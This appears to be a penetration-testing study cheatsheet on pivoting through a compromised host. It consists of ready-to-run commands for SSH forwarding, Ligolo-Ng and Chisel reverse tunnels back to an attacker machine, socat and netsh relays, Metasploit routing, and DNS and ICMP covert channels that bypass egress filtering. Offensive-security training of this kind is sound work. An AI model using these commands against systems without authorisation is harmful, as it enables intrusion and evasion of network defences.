# 📋 Port-Forwarding & Tunnelling — MASTER CHEATSHEET
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ PIVOT_HUB]]  ·  [[🔄 00_PIVOT_WORKFLOW]]

> [!TLDR]
> **One page. Pick the tool by your constraints, copy the line, go.** Deep dives live in the sibling notes.
> **Legend:** `KALI=192.168.1.2` (you) · `PIVOT` (foothold) · `TARGET` (internal host you can't reach).

---

# 🧭 PICK-A-TOOL (read this first)
> [!oracle] "Which one should I use?"
> | Your situation | Reach for | Why |
> | :--- | :--- | :--- |
> | SSH creds on pivot, **one** service | `ssh -L` | zero tooling, point-to-point |
> | SSH creds, **whole subnet** | `ssh -D` + proxychains | instant SOCKS |
> | Can't reach pivot, it reaches **you** | `ssh -R` / **chisel reverse** / revsocks | firewall-friendly |
> | Want **native** scans (SYN/UDP/ICMP) | **Ligolo-Ng** | real TUN interface |
> | No SSH, HTTP-only egress | **Chisel** (`--reverse`) | tunnels over WS/HTTP |
> | Transparent subnet route, have root | **sshuttle** | VPN-like, no prefixes |
> | Just bounce one TCP port | **socat** relay | no SSH needed |
> | Only **DNS** egress | **dnscat2** | tunnel over :53 |
> | Only **ICMP** egress | **icmptunnel** | tunnel over ping |
> | Windows, no OpenSSH | **plink.exe** / chisel.exe | native PuTTY CLI |

> [!WARNING] The SOCKS tax (applies to ssh -D, chisel SOCKS, metasploit SOCKS)
> Through any SOCKS proxy: **`nmap -sT -Pn -n` only**. No SYN, no UDP, no ICMP/ping. Need those? → **Ligolo-Ng**.

---

# 🔐 SSH  → [[🔐 02_SSH_Tunneling]]
```bash
ssh -L 7000:TARGET:22 user@PIVOT          # Local: bring TARGET:22 to KALI:7000
ssh -R 7000:TARGET:22 user@KALI           # Remote: run ON pivot, opens KALI:7000
ssh -D 1080 user@PIVOT                     # Dynamic: SOCKS5 on 127.0.0.1:1080
ssh -L 7000:TARGET:22 -N -f user@PIVOT     # -N no shell, -f background
```

# 🦎 LIGOLO-NG  → [[🦎 03_Ligolo-NG]]
```bash
sudo ip tuntap add user $(whoami) mode tun ligolo && sudo ip link set ligolo up
ligolo-proxy --selfcert                                   # KALI
./agent -connect 192.168.1.2:11601 -ignore-cert          # PIVOT
# in proxy:  session → autoroute  (or interface_create / interface_add_route / tunnel_start)
listener_add --addr 0.0.0.0:4443 --to 0.0.0.0:1234       # relay shells/files back
```

# 🧅 CHISEL  → [[🧅 04_Chisel]]
```bash
./chisel server -p 8000 --reverse                         # KALI
./chisel client 192.168.1.2:8000 R:5000:TARGET:80         # PIVOT: reverse single port
./chisel client 192.168.1.2:8000 R:socks                  # PIVOT: reverse SOCKS (KALI:1080)
```

# 🧦 PROXYCHAINS / SSHUTTLE / SOCAT  → [[🧦 05_Proxychains_Socks_Sshuttle]]
```bash
# proxychains4.conf →  socks5 127.0.0.1 1080
proxychains4 nmap -sT -Pn -n -p 445,3389 192.168.10.0/24
sudo sshuttle -r user@PIVOT 192.168.10.0/24 --dns          # transparent subnet route
socat TCP-LISTEN:1234,fork,reuseaddr TCP:TARGET:80 &       # dumb TCP relay on PIVOT
```

# 🪟 WINDOWS — PLINK / NETSH
```powershell
plink.exe -L 7000:TARGET:80 user@PIVOT                     # local fwd
plink.exe -D 8000 user@PIVOT                               # dynamic/SOCKS
cmd /c echo y | plink.exe -ssh -R 7000:127.0.0.1:3389 user@KALI -pw 'Pass'
# netsh (admin) — Windows native port proxy:
netsh interface portproxy add v4tov4 listenport=3340 listenaddress=0.0.0.0 connectport=3389 connectaddress=TARGET
netsh interface portproxy show all
netsh interface portproxy delete v4tov4 listenport=3340 listenaddress=0.0.0.0   # cleanup
```

# 🧰 METASPLOIT
```text
portfwd add -l 8081 -p 8080 -r 127.0.0.1            # single port via session
use post/multi/manage/autoroute ; set session 1 ; run
use auxiliary/server/socks_proxy ; set VERSION 5 ; run
```

---

# 🕳️ COVERT-CHANNEL TUNNELS (egress filtered to DNS/ICMP)
> [!WHEN] TCP egress is blocked but DNS or ICMP leaks out
```bash
# DNS (dnscat2) — tunnel SSH to internal 22 over :53
./dnscat --dns server=192.168.1.2,port=53     # client on PIVOT
#   in dnscat:  session -i 1 → shell → listen 127.0.0.1:8888 TARGET:22
ssh msfadmin@127.0.0.1 -p 8888

# ICMP (icmptunnel) — SSH inside ping
echo 1 > /proc/sys/net/ipv4/icmp_echo_ignore_all      # both ends
./icmptunnel -s   # server(PIVOT)   |   ./icmptunnel 192.168.1.108  # client(KALI)
# assign tun0 10.0.0.1/24 (server) & 10.0.0.2/24 (client), then: ssh user@10.0.0.1
```

> [!DANGER] Teardown checklist — every engagement
> - Kill every `ssh -N -f` / chisel / socat / agent PID you spawned.
> - `netsh ... portproxy delete` any Windows proxies.
> - Ligolo: `tunnel_stop`, `listener_stop`, `route_del`, `ifdel`.
> - Re-enable `icmp_echo_ignore_all=0` if you changed it. Stale tunnels = easy blue-team wins + broken labs.

---

## 🔗 The set
[[🔐 02_SSH_Tunneling]] · [[🦎 03_Ligolo-NG]] · [[🧅 04_Chisel]] · [[🧦 05_Proxychains_Socks_Sshuttle]] · [[🗺️ 01_Network_Discovery]]

> [!INFO] 🗂️ Navigation
> 🏛️ [[🏛️ HOME]] · [[🗂️ PIVOT_HUB]] · [[🔄 00_PIVOT_WORKFLOW]]
